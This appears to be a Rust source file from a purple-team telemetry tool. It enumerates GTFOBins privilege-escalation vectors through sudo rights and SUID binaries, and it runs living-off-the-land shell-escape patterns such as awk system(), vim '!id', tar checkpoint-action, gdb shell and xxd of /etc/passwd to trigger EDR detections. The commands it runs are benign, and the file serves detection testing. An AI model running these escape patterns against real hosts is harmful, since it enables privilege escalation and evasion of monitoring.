    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let check_sudo = config
                .parameters
                .get("check_sudo")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            let check_suid = config
                .parameters
                .get("check_suid")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            let generate_telemetry = config
                .parameters
                .get("generate_telemetry")
                .unwrap_or(&"true".to_string())
                .to_lowercase()
                == "true";

            debug!("[T1548-GTFOBINS] Starting GTFOBins privilege escalation probe");
            debug!(
                "[T1548-GTFOBINS] Parameters: check_sudo={}, check_suid={}, generate_telemetry={}",
                check_sudo, check_suid, generate_telemetry
            );

            if dry_run {
                info!("[DRY RUN] Would perform GTFOBins privilege escalation probe:");
                info!("[DRY RUN] - Enumerate 100+ GTFOBins binaries on system");
                if check_sudo {
                    info!("[DRY RUN] - Parse sudo permissions with 'sudo -l'");
                }
                if check_suid {
                    info!("[DRY RUN] - Scan for SUID binaries in /usr/bin, /usr/sbin, /bin, /sbin");
                }
                info!("[DRY RUN] - Cross-reference findings against GTFOBins database");
                info!("[DRY RUN] - Report exploitable binaries with shell escape sequences");
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: "DRY RUN: Would perform GTFOBins privilege escalation probe"
                        .to_string(),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            info!("[T1548-GTFOBINS] Starting comprehensive GTFOBins enumeration");

            let gtfobins_db = get_gtfobins_database();
            debug!(
                "[T1548-GTFOBINS] Loaded {} GTFOBins entries from database",
                gtfobins_db.len()
            );

            let mut exploitable: Vec<ExploitableBinary> = Vec::new();
            let mut sudo_entries: HashMap<String, bool> = HashMap::new();
            let mut suid_binaries: Vec<String> = Vec::new();

            // Enumerate which GTFOBins binaries exist on the system
            info!("[T1548-GTFOBINS] Enumerating GTFOBins binaries on system");

            // Only what nobody else can change is ever started, or counted:
            // these run below, by absolute path, perhaps as root.
            let (binary_paths, mut refused) = find_binaries(&gtfobins_db, &COMMON_PATHS);
            let binaries_found = binary_paths.len();
            for (binary, path) in &binary_paths {
                debug!("[T1548-GTFOBINS] Found: {binary} at {path}");
            }

            info!(
                "[T1548-GTFOBINS] Found {}/{} GTFOBins binaries on system",
                binaries_found,
                gtfobins_db.len()
            );

            // Parse sudo permissions
            if check_sudo {
                info!("[T1548-GTFOBINS] Parsing sudo permissions with 'sudo -l'");
                debug!("[T1548-GTFOBINS] Executing: sudo -l -n 2>/dev/null");

                match Command::new("sudo").args(["-l", "-n"]).output().await {
                    Ok(output) => {
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        debug!("[T1548-GTFOBINS] sudo -l output: {} bytes", stdout.len());

                        let rights = SudoRights::parse(&stdout);
                        for entry in &gtfobins_db {
                            let installed = binary_paths.contains_key(entry.binary);
                            if rights.allow(entry.binary, installed) {
                                debug!("[T1548-GTFOBINS] Sudo allows: {}", entry.binary);
                                sudo_entries.insert(entry.binary.to_string(), true);
                            }
                        }

                        info!(
                            "[T1548-GTFOBINS] Found {} sudo-allowed GTFOBins entries",
                            sudo_entries.len()
                        );
                    }
                    Err(e) => {
                        debug!(
                            "[T1548-GTFOBINS] sudo -l failed (expected if no sudo access): {}",
                            e
                        );
                        info!("[T1548-GTFOBINS] Could not query sudo permissions (may require password)");
                    }
                }
            }

            // Scan for SUID binaries
            if check_suid {
                info!("[T1548-GTFOBINS] Scanning for SUID binaries");

                for base_path in &COMMON_PATHS {
                    debug!("[T1548-GTFOBINS] Scanning for SUID in: {}", base_path);

                    match Command::new("find")
                        .args([base_path, "-perm", "-4000", "-type", "f"])
                        .output()
                        .await
                    {
                        Ok(output) => {
                            let stdout = String::from_utf8_lossy(&output.stdout);
                            let (names, not_run) = suid_names(&stdout);
                            for name in &names {
                                debug!("[T1548-GTFOBINS] Found SUID binary: {name} (in {base_path})");
                            }
                            suid_binaries.extend(names);
                            refused.extend(not_run);
                        }
                        Err(e) => {
                            debug!("[T1548-GTFOBINS] find in {} failed: {}", base_path, e);
                        }
                    }
                }

                info!(
                    "[T1548-GTFOBINS] Found {} SUID binaries",
                    suid_binaries.len()
                );
            }

            refused.sort();
            refused.dedup();
            for line in &refused {
                warn!("[T1548-GTFOBINS] {line}");
            }

            // Cross-reference and build exploitable list
            info!("[T1548-GTFOBINS] Cross-referencing against GTFOBins database");

            for entry in &gtfobins_db {
                let has_binary = binary_paths.contains_key(entry.binary);
                let sudo_allowed = sudo_entries.contains_key(entry.binary);
                let suid_set = suid_binaries.contains(&entry.binary.to_string());

                if has_binary && (sudo_allowed || suid_set) {
                    let binary_path = binary_paths.get(entry.binary).cloned().unwrap_or_default();

                    debug!(
                        "[T1548-GTFOBINS] EXPLOITABLE: {} (sudo={}, suid={})",
                        entry.binary, sudo_allowed, suid_set
                    );
                    debug!("[T1548-GTFOBINS]   Method: {}", entry.escape_method);
                    debug!("[T1548-GTFOBINS]   Command: {}", entry.shell_command);

                    exploitable.push(ExploitableBinary {
                        binary_path,
                        binary_name: entry.binary.to_string(),
                        sudo_allowed,
                        suid_set,
                        escape_method: entry.escape_method.to_string(),
                        shell_command: entry.shell_command.to_string(),
                        category: entry.category.to_string(),
                    });
                }
            }

            // Generate telemetry by running GTFOBins exploitation commands
            if generate_telemetry && !exploitable.is_empty() {
                info!("[T1548-GTFOBINS] Generating telemetry with GTFOBins exploitation attempts");

                for exp in &exploitable {
                    let started = Instant::now();
                    debug!(
                        "[T1548-GTFOBINS] Attempting exploitation pattern for: {} (path={})",
                        exp.binary_name, exp.binary_path
                    );

                    // Baseline telemetry: --version with stdin/stdout/stderr nulled
                    // and a hard timeout. Some binaries ignore --version and drop to
                    // a prompt; the timeout guarantees forward progress.
                    let baseline = run_bounded(&exp.binary_path, &["--version"]).await;
                    debug!(
                        "[T1548-GTFOBINS]   baseline --version: {} ({}ms elapsed)",
                        baseline,
                        started.elapsed().as_millis()
                    );

                    // Attempt actual GTFOBins exploitation commands (safely exit after).
                    // These generate high-value telemetry for EDR detection.
                    let exploit_start = Instant::now();
                    let outcome = match exp.binary_name.as_str() {
                        // Vim family: invoke in Ex mode (-E), silent (-s), with stdin
                        // nulled by run_bounded. ':qa!' force-quits all buffers so the
                        // process always exits even if a swap-file warning would pop up.
                        // Skips the original ':!echo' shell-out: that would re-enter
                        // an interactive prompt on nvi / vim.tiny and is not needed
                        // for telemetry purposes.
                        "vim" | "vi" | "vimdiff" | "rvim" | "rview" | "view" | "nvim" | "ex" => {
                            run_bounded(
                                &exp.binary_path,
                                &["-E", "-s", "-c", ":qa!"],
                            )
                            .await
                        }
                        // isolated (python may be 2, which has no -I)
                        "python" => {
                            run_bounded(
                                &exp.binary_path,
                                &["-E", "-s", "-c", "import os; print('signalbench_privesc_test')"],
                            )
                            .await
                        }
                        "python3" => {
                            run_bounded(
                                &exp.binary_path,
                                &["-I", "-c", "import os; print('signalbench_privesc_test')"],
                            )
                            .await
                        }
                        "perl" => {
                            run_bounded(
                                &exp.binary_path,
                                &["-e", "print 'signalbench_privesc_test\\n'"],
                            )
                            .await
                        }
                        "awk" | "gawk" | "mawk" | "nawk" => {
                            run_bounded(
                                &exp.binary_path,
                                &["BEGIN {print \"signalbench_privesc_test\"}"],
                            )
                            .await
                        }
                        "find" => {
                            run_bounded(
                                &exp.binary_path,
                                &[
                                    "/tmp",
                                    "-maxdepth",
                                    "1",
                                    "-name",
                                    "signalbench*",
                                    "-exec",
                                    "echo",
                                    "privesc_test",
                                    ";",
                                ],
                            )
                            .await
                        }
                        "nmap" => {
                            run_bounded(&exp.binary_path, &["--script-help=*"]).await
                        }
                        // Known TTY-grabbers: do NOT fall into the default --help
                        // branch (some of these will sit at a prompt regardless).
                        // The baseline --version above is already enough telemetry.
                        name if INTERACTIVE_TTY_BINARIES.contains(&name) => {
                            debug!(
                                "[T1548-GTFOBINS]   skipping interactive follow-up for {} (baseline only)",
                                name
                            );
                            "skipped_interactive"
                        }
                        _ => {
                            // Default: run with --help for other binaries
                            run_bounded(&exp.binary_path, &["--help"]).await
                        }
                    };

                    debug!(
                        "[T1548-GTFOBINS]   exploitation outcome for {}: {} ({}ms exploit, {}ms total)",
                        exp.binary_name,
                        outcome,
                        exploit_start.elapsed().as_millis(),
                        started.elapsed().as_millis()
                    );

                    if outcome == "timed_out" {
                        warn!(
                            "[T1548-GTFOBINS] {} timed out after {:?}; child killed",
                            exp.binary_name, GTFOBINS_CMD_TIMEOUT
                        );
                    }
                }

                info!(
                    "[T1548-GTFOBINS] Generated exploitation telemetry for {} binaries",
                    exploitable.iter().filter(|e| !never_started(&e.binary_path)).count()
                );
            }

            // Build result message
            let mut result_lines = Vec::new();
            result_lines.push("GTFOBins Privilege Escalation Probe Results:".to_string());
            result_lines.push(format!(
                "  [INFO] Scanned {} GTFOBins binaries",
                gtfobins_db.len()
            ));
            result_lines.push(format!(
                "  [INFO] Found {} binaries installed on system",
                binaries_found
            ));
            result_lines.push(format!(
                "  [INFO] Found {} sudo-allowed binaries",
                sudo_entries.len()
            ));
            result_lines.push(format!(
                "  [INFO] Found {} SUID binaries",
                suid_binaries.len()
            ));
            result_lines.extend(refused.iter().map(|line| format!("  [WARN] {line}")));
            result_lines.push(String::new());

            if exploitable.is_empty() {
                result_lines.push(
                    "  [OK] No exploitable GTFOBins privilege escalation vectors found".to_string(),
                );
            } else {
                result_lines.push(format!(
                    "  [WARN] Found {} EXPLOITABLE privilege escalation vectors:",
                    exploitable.len()
                ));
                result_lines.push(String::new());

                for exp in &exploitable {
                    let access_type = if exp.sudo_allowed && exp.suid_set {
                        "SUDO+SUID"
                    } else if exp.sudo_allowed {
                        "SUDO"
                    } else {
                        "SUID"
                    };

                    result_lines.push(format!(
                        "  [{}] {} ({})",
                        access_type, exp.binary_name, exp.binary_path
                    ));
                    result_lines.push(format!("      Method: {}", exp.escape_method));
                    result_lines.push(format!("      Escape: {}", exp.shell_command));
                }
            }

            let result_message = result_lines.join("\n");
            info!("{}", result_message);

            // Create artefact file with findings: which binaries here are
            // the way to root, so owner-only and never through a file or
            // link someone else left at the path
            let mut artifacts = Vec::new();
            match RunLog::create(None, "/tmp/signalbench_gtfobins_probe.txt") {
                Ok((artefact_path, mut file)) => {
                    use std::io::Write;
                    let _ = writeln!(file, "SignalBench GTFOBins Probe Results");
                    let _ = writeln!(file, "Generated: {}", chrono::Local::now());
                    let _ = writeln!(file);
                    let _ = writeln!(file, "{}", result_message);
                    artifacts.push(artefact_path);
                }
                Err(e) => warn!("[T1548-GTFOBINS] no results file: {e}"),
            }

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: true,
                message: result_message,
                cleanup_required: !artifacts.is_empty(),
                artifacts,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

// =============================================================================
// T1218: LOLBin Proxy Execution (Linux)
// =============================================================================
//
// Whereas T1548-GTFOBINS probes for exploitable binaries, this technique
// actually executes a curated set of LOLBin (Living Off the Land Binary)
// abuse patterns.  Each pattern spawns a child process from a binary that
// EDR / parent-process heuristics do not expect to launch shells -- the
// parent-process anomaly is the detection signal regardless of what the
// child does.
//
// All child commands are safe and read-only: `id`, `hostname`, `whoami`,
// and the like.  Nothing is escalated, written, or exfiltrated.  The TTP
// signal lives in the syscall trace: awk fork+exec of /bin/sh, vim
// shell-out, find -exec spawn, etc.
//
// Reference: https://gtfobins.github.io/  -- abuse column entries that are
// flagged as "Shell" (interactive shell escape from a typically non-shell
// binary).  Patterns below are the subset that work in a non-interactive
// batch context.
//

/// A single LOLBin abuse pattern: friendly name, binary that must exist
/// for the pattern to run, and the full argv to execute.  argv[0] is the
/// binary that gets spawned (also used for `which` existence check).
struct LolbinPattern {
    name: &'static str,
    binary: &'static str,
    argv: &'static [&'static str],
    /// Brief description of the abuse vector for logging.
    vector: &'static str,
}

const LOLBIN_PATTERNS: &[LolbinPattern] = &[
    LolbinPattern {
        name: "awk-system",
        binary: "awk",
        argv: &["awk", "BEGIN{system(\"id\")}"],
        vector: "awk BEGIN block invokes system() -- awk forking /bin/sh",
    },
    LolbinPattern {
        name: "find-exec",
        binary: "find",
        // -maxdepth 0 matches the start point exactly once (val110 PE-03:
        // `-name .` never matches under /tmp, so -exec never ran)
        argv: &["find", "/tmp", "-maxdepth", "0", "-exec", "id", ";"],
        vector: "find -exec spawn -- find forking a command per match",
    },
    LolbinPattern {
        name: "find-exec-awk",
        binary: "find",
        argv: &[
            "find", "/tmp", "-maxdepth", "0", "-exec", "awk",
            "BEGIN{system(\"id\")}", ";",
        ],
        vector: "find -exec chaining into awk system() -- two-hop LOLBin chain matching real OPSEC",
    },
    LolbinPattern {
        name: "vim-shell",
        binary: "vim",
        argv: &["vim", "-E", "-s", "-c", "!id", "-c", "qa!"],
        vector: "vim Ex-mode shell-out (vim -E -c '!cmd') -- editor spawning shell",
    },
    LolbinPattern {
        name: "vi-shell",
        binary: "vi",
        argv: &["vi", "-e", "-s", "-c", "!id", "-c", "qa!"],
        vector: "vi Ex-mode shell-out -- legacy editor spawning shell",
    },
    LolbinPattern {
        name: "ex-shell",
        binary: "ex",
        argv: &["ex", "-s", "-c", "!id", "-c", "qa!"],
        vector: "ex line-editor shell escape -- ex(1) forking shell",
    },
    LolbinPattern {
        name: "python-os-system",
        binary: "python3",
        argv: &["python3", "-I", "-c", "import os; os.system('id')"],
        vector: "python3 -c invoking os.system() -- interpreter spawning shell",
    },
    LolbinPattern {
        name: "python-subprocess",
        binary: "python3",
        // -I: `-c` puts the current directory first on the module path
        // otherwise, and a subprocess.py planted there would run instead
        argv: &["python3", "-I", "-c", "import subprocess; subprocess.run(['id'])"],
        vector: "python3 subprocess.run -- direct child without shell",
    },
    LolbinPattern {
        name: "perl-system",
        binary: "perl",
        argv: &["perl", "-e", "system('id')"],
        vector: "perl -e system() -- interpreter spawning shell",
    },
    LolbinPattern {
        name: "perl-backticks",
        binary: "perl",
        argv: &["perl", "-e", "print `id`"],
        vector: "perl backticks -- interpreter capturing shell output",
    },
    LolbinPattern {
        name: "ruby-system",
        binary: "ruby",
        argv: &["ruby", "-e", "system('id')"],
        vector: "ruby -e system() -- interpreter spawning shell",
    },
    LolbinPattern {
        name: "xxd-passwd",
        binary: "xxd",
        argv: &["xxd", "/etc/passwd"],
        vector: "xxd reading /etc/passwd -- canonical hex-dump exfil pattern",
    },
    LolbinPattern {
        name: "sed-exec",
        binary: "sed",
        argv: &["sed", "1e id", "/etc/hostname"],
        vector: "sed e-command shell execution -- sed forking /bin/sh per line",
    },
    LolbinPattern {
        name: "env-exec",
        binary: "env",
        argv: &["env", "id"],
        vector: "env <cmd> wrapper -- env(1) execving an arbitrary binary",
    },
    LolbinPattern {
        name: "tar-checkpoint",
        binary: "tar",
        argv: &[
            "tar",
            "-cf",
            "/dev/null",
            "--checkpoint=1",
            "--checkpoint-action=exec=id",
            "/etc/hostname",
        ],
        vector: "tar --checkpoint-action=exec -- archiver spawning arbitrary command",
    },
    LolbinPattern {
        name: "gdb-batch-shell",
        binary: "gdb",
        argv: &["gdb", "-q", "-batch", "-ex", "shell id"],
        vector: "gdb -batch -ex 'shell cmd' -- debugger spawning shell",
    },
    LolbinPattern {
        name: "expect-spawn",
        binary: "expect",
        argv: &["expect", "-c", "spawn id; expect"],
        vector: "expect spawn -- TCL automation tool launching a child",
    },
];

pub struct LolbinAbuseExecution {}

#[async_trait]
impl AttackTechnique for LolbinAbuseExecution {
    fn info(&self) -> Technique {
        Technique {
            id: "T1218".to_string(),
            name: "LOLBin Proxy Execution (Linux)".to_string(),
            description: "Executes a curated set of LOLBin (Living Off the Land Binary) \
                          abuse patterns that spawn child processes from binaries that \
                          parent-process heuristics do not expect to fork shells -- awk \
                          BEGIN{system()}, vim Ex-mode shell-out, find -exec, perl/python/ \
                          ruby -e system(), xxd of /etc/passwd, tar --checkpoint-action= \
                          exec, gdb -batch -ex shell, and several others.  All child \
                          commands are read-only (id, hostname); the TTP signal is the \
                          fork+exec anomaly itself, not the command output.  Whereas \
                          T1548-GTFOBINS only probes the system for exploitable binaries, \
                          this technique actually executes the abuse patterns so EDR \
                          parent-process and unusual-child-spawn rules fire.  Patterns \
                          for missing binaries are skipped cleanly.".to_string(),
            category: "defense_evasion".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "patterns".to_string(),
                    description: "Comma-separated list of pattern names to run (default: \
                                  all available patterns).  See LOLBIN_PATTERNS constant \
                                  for the full set: awk-system, find-exec, vim-shell, \
                                  vi-shell, ex-shell, python-os-system, python-subprocess, \
                                  perl-system, perl-backticks, ruby-system, xxd-passwd, \
                                  sed-exec, env-exec, tar-checkpoint, gdb-batch-shell, \
                                  expect-spawn"
                        .to_string(),
                    required: false,
                    default: Some("all".to_string()),
                },
                TechniqueParameter {
                    name: "delay_ms".to_string(),
                    description: "Milliseconds to sleep between patterns (default 250)".to_string(),
                    required: false,
                    default: Some("250".to_string()),
                },
            ],
            detection: "Monitor for parent-process / child-process pairs where the parent \
                        is a typically non-shell binary (awk, vim, find, perl, python, \
                        sed, tar, gdb, expect) and the child is /bin/sh, /bin/bash, or \
                        a process commonly invoked from shell pipelines (id, whoami, \
                        cat, hostname).  EDR products with parent-process anomaly \
                        heuristics (CrowdStrike Falcon, Microsoft Defender for \
                        Endpoint, SentinelOne, Elastic Defend) flag these patterns as \
                        living-off-the-land binary abuse.  Specific signals: awk forking \
                        /bin/sh; vim with -c '!cmd' arguments; find with -exec; perl/ \
                        python/ruby -e flags carrying system()/exec() calls; tar with \
                        --checkpoint-action=exec; gdb -batch -ex 'shell ...'; xxd \
                        reading /etc/passwd or /etc/shadow.".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec![],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let patterns_arg = config
                .parameters
                .get("patterns")
                .cloned()
                .unwrap_or_else(|| "all".to_string());
            let delay_ms: u64 = config
                .parameters
                .get("delay_ms")
                .and_then(|s| s.parse().ok())
                .unwrap_or(250);

            let selected: Vec<&LolbinPattern> = if patterns_arg.trim() == "all" {
                LOLBIN_PATTERNS.iter().collect()
            } else {
                let want: Vec<&str> = patterns_arg
                    .split(',')
                    .map(|s| s.trim())
                    .filter(|s| !s.is_empty())
                    .collect();
                LOLBIN_PATTERNS
                    .iter()
                    .filter(|p| want.contains(&p.name))
                    .collect()
            };

            if selected.is_empty() {
                return Err(format!(
                    "No LOLBin patterns matched '{}'.  Available: {}",
                    patterns_arg,
                    LOLBIN_PATTERNS
                        .iter()
                        .map(|p| p.name)
                        .collect::<Vec<_>>()
                        .join(",")
                ));
            }

            if dry_run {
                info!("[DRY RUN] Would execute {} LOLBin abuse patterns:", selected.len());
                for p in &selected {
                    info!(
                        "[DRY RUN]   [{}] binary={} argv={:?} -- {}",
                        p.name, p.binary, p.argv, p.vector
                    );
                }
                return Ok(SimulationResult {
                    technique_id: self.info().id,
                    success: true,
                    message: format!(
                        "DRY RUN: Would execute {} LOLBin abuse patterns",
                        selected.len()
                    ),
                    artifacts: vec![],
                    cleanup_required: false,
                });
            }

            info!(
                "Starting T1218 LOLBin proxy execution -- {} patterns, {}ms delay",
                selected.len(),
                delay_ms
            );

            let mut executed = 0usize;
            let mut skipped_missing = 0usize;
            let mut failed = 0usize;
            for p in &selected {
                // Skip cleanly if the binary is not on PATH (no telemetry value
                // in running a command we know will not start).
                let which_status = Command::new("which")
                    .arg(p.binary)
                    .output()
                    .await;
                let binary_present = matches!(&which_status, Ok(o) if o.status.success());
                if !binary_present {
                    if config.force {
                        warn!(
                            "  [!] [{}] binary {} not found on PATH -- attempting anyway (force mode)",
                            p.name, p.binary
                        );
                    } else {
                        info!("  [--] [{}] binary {} not present -- skipped", p.name, p.binary);
                        skipped_missing += 1;
                        continue;
                    }
                }

                info!("  [-->] [{}] {}", p.name, p.vector);
                debug!("    argv = {:?}", p.argv);
                let argv = p.argv;
                let started = Instant::now();
                // From /: gdb and others read files of the current directory
                let exec_result = Command::new(argv[0])
                    .args(&argv[1..])
                    .current_dir("/")
                    .limit(Duration::from_secs(5))
                    .output()
                    .await;
                let elapsed_ms = started.elapsed().as_millis();
                match exec_result {
                    Ok(output) => {
                        let ec = output.status.code().unwrap_or(-1);
                        let stdout = String::from_utf8_lossy(&output.stdout);
                        let first_line = stdout.lines().next().unwrap_or("").trim();
                        if ec == 0 {
                            info!(
                                "  [OK]   [{}] exit=0 ({}ms){}",
                                p.name,
                                elapsed_ms,
                                if first_line.is_empty() {
                                    String::new()
                                } else {
                                    format!(" output={}", first_line)
                                }
                            );
                            executed += 1;
                        } else {
                            info!(
                                "  [INFO] [{}] exit={} ({}ms) -- non-zero exit still \
                                 produces parent/child telemetry",
                                p.name, ec, elapsed_ms
                            );
                            executed += 1;
                        }
                    }
                    Err(e) => {
                        warn!("  [FAIL] [{}] {}", p.name, e);
                        failed += 1;
                    }
                }

                if delay_ms > 0 {
                    tokio::time::sleep(Duration::from_millis(delay_ms)).await;
                }
            }

            let summary = format!(
                "T1218 LOLBin abuse complete: {} executed, {} skipped (binary missing), \
                 {} failed out of {} selected patterns",
                executed,
                skipped_missing,
                failed,
                selected.len()
            );
            info!("{}", summary);

            Ok(SimulationResult {
                technique_id: self.info().id,
                success: executed > 0,
                message: summary,
                // This technique writes nothing to disk; only ephemeral child-
                // process exec events.  No artefacts to clean up.
                artifacts: vec![],
                cleanup_required: false,
            })
        })
    }

    fn cleanup<'a>(&'a self, _artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move {
            // No persistent artefacts -- LOLBin abuse runs purely as fork+exec
            // events.  Nothing to remove.
            debug!("[T1218] LOLBin abuse cleanup is a no-op (no persistent artefacts)");
            Ok(())
        })
    }
}

#[cfg(test)]
mod val110_tests {
    use super::*;

    /// The rule for every python3 a root run starts: isolated, or a module
    /// planted in the current directory runs as root.
    #[test]
    fn python_patterns_run_isolated() {
        let python: Vec<_> = LOLBIN_PATTERNS.iter().filter(|p| p.binary == "python3").collect();
        assert_eq!(python.len(), 2);
        for p in python {
            assert_eq!(p.argv[..2], ["python3", "-I"], "{}", p.name);
        }
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("subprocess.py"), "print('PLANTED')\n").unwrap();
        let p = LOLBIN_PATTERNS.iter().find(|p| p.name == "python-subprocess").unwrap();
        let Ok(out) = crate::utils::subprocess::StdCommand::new(p.argv[0])
            .args(&p.argv[1..])
            .current_dir(dir.path())
            .output()
        else {
            return; // no python3 here
        };
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(stdout.contains("uid=") && !stdout.contains("PLANTED"), "{stdout}");
    }

    /// rc3 RA-1: whatever lay in /usr/local/bin was run as root, whoever
    /// could write there or to where a link of it led.
    #[test]
    fn a_program_another_user_can_change_is_never_run() {
        use std::os::unix::fs::{symlink, PermissionsExt};
        let t = tempfile::tempdir().unwrap();
        let dir = |name: &str, mode: u32| {
            let d = t.path().join(name);
            std::fs::create_dir(&d).unwrap();
            std::fs::set_permissions(&d, std::fs::Permissions::from_mode(mode)).unwrap();
            d
        };
        let (open, local) = (dir("open", 0o777), dir("local", 0o755));
        for file in [open.join("pry"), open.join("node"), local.join("vim")] {
            std::fs::write(&file, "#!/bin/sh\n").unwrap();
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o4755)).unwrap();
        }
        symlink(open.join("node"), local.join("node")).unwrap();
        let db: Vec<_> =
            get_gtfobins_database().into_iter().filter(|e| ["pry", "node", "vim"].contains(&e.binary)).collect();
        assert_eq!(db.len(), 3);
        let at = |d: &Path, n: &str| d.join(n).to_string_lossy().into_owned();
        let (found, refused) = find_binaries(&db, &[local.to_str().unwrap(), open.to_str().unwrap()]);
        assert_eq!(found, HashMap::from([("vim".to_string(), at(&local, "vim"))]));
        assert_eq!(refused.len(), 3, "{refused:?}");
        for line in &refused {
            assert!(line.contains("another user can change") && line.ends_with("not run"), "{line}");
        }
        // nor does a set-uid file of theirs make the real one a finding
        let listed = format!("{}\n{}\n", at(&open, "pry"), at(&local, "vim"));
        let (names, refused) = suid_names(&listed);
        assert_eq!((names, refused.len()), (vec!["vim".to_string()], 1));
    }

    /// rc3 RA-4: the `(ALL)` of a runas list was read as every command, and
    /// any text of the line as a program's name.
    /// rc3 GTF-CPAN: `cpan --version` run as root configured itself in root's
    /// home, and nothing took that away again.
    #[tokio::test]
    async fn cpan_is_reported_and_never_started() {
        use std::os::unix::fs::PermissionsExt;
        let t = tempfile::tempdir().unwrap();
        for (name, outcome, started) in [("cpan", "not_started", false), ("gem", "ok", true)] {
            let (program, mark) = (t.path().join(name), t.path().join(format!("{name}.ran")));
            std::fs::write(&program, format!("#!/bin/sh\necho \"$1\" >> '{}'\n", mark.display())).unwrap();
            std::fs::set_permissions(&program, std::fs::Permissions::from_mode(0o755)).unwrap();
            for option in ["--version", "--help"] {
                assert_eq!(run_bounded(program.to_str().unwrap(), &[option]).await, outcome, "{name} {option}");
            }
            assert_eq!(mark.exists(), started, "{name}");
        }
        assert!(get_gtfobins_database().iter().any(|e| e.binary == "cpan"), "still reported");
    }

    #[test]
    fn sudo_rights_are_those_the_line_gives() {
        let allowed = |line: &str| -> Vec<&'static str> {
            let listing = format!(
                "Matching Defaults entries for u on h:\n    env_reset, secure_path=/usr/bin\\:/bin\n\n\
                 User u may run the following commands on h:\n    {line}\n"
            );
            let rights = SudoRights::parse(&listing);
            let mut names: Vec<_> =
                get_gtfobins_database().iter().map(|e| e.binary).filter(|b| rights.allow(b, *b != "zsh")).collect();
            names.sort();
            names.dedup();
            names
        };
        assert!(allowed("(ALL) NOPASSWD: /usr/bin/ls").is_empty());
        assert_eq!(allowed("(root) NOPASSWD: /usr/sbin/service nginx restart"), ["service"]);
        assert_eq!(allowed("(root) NOPASSWD: /usr/bin/rsync"), ["rsync"]);
        assert_eq!(
            allowed("(root) SETENV: NOPASSWD: /usr/bin/vim /etc/a\\, b, PASSWD: /usr/bin/awk, !/usr/bin/tar"),
            ["awk", "vim"]
        );
        for line in ["(ALL : ALL) ALL", "(ALL) ALL", "(root) NOPASSWD: ALL", "(www) NOPASSWD: ALL"] {
            let all = allowed(line);
            assert!(all.len() > 100 && all.contains(&"vim") && !all.contains(&"zsh"), "{line}: {}", all.len());
        }
        assert!(!allowed("(ALL) ALL, !/usr/bin/vim").contains(&"vim"));
        assert!(allowed("(ALL, !root) ALL").is_empty());
        assert!(allowed("(www) /usr/bin/vim").is_empty());
        assert!(SudoRights::parse("Sorry, user u may not run sudo on h.\n").named.is_empty());
    }

    /// val110 PE-03: the find patterns never fired -exec.  Run them for real
    /// (find and awk are on every CI and lab host) and require id's output.
    #[test]
    fn the_find_patterns_really_exec_their_child() {
        for name in ["find-exec", "find-exec-awk"] {
            let p = LOLBIN_PATTERNS.iter().find(|p| p.name == name).unwrap();
            let out = crate::utils::subprocess::StdCommand::new(p.argv[0])
                .args(&p.argv[1..])
                .output()
                .unwrap();
            let stdout = String::from_utf8_lossy(&out.stdout);
            assert!(stdout.contains("uid="), "{name}: -exec did not run: {stdout:?}");
            assert_eq!(stdout.matches("uid=").count(), 1, "{name} must exec once");
        }
    }
}
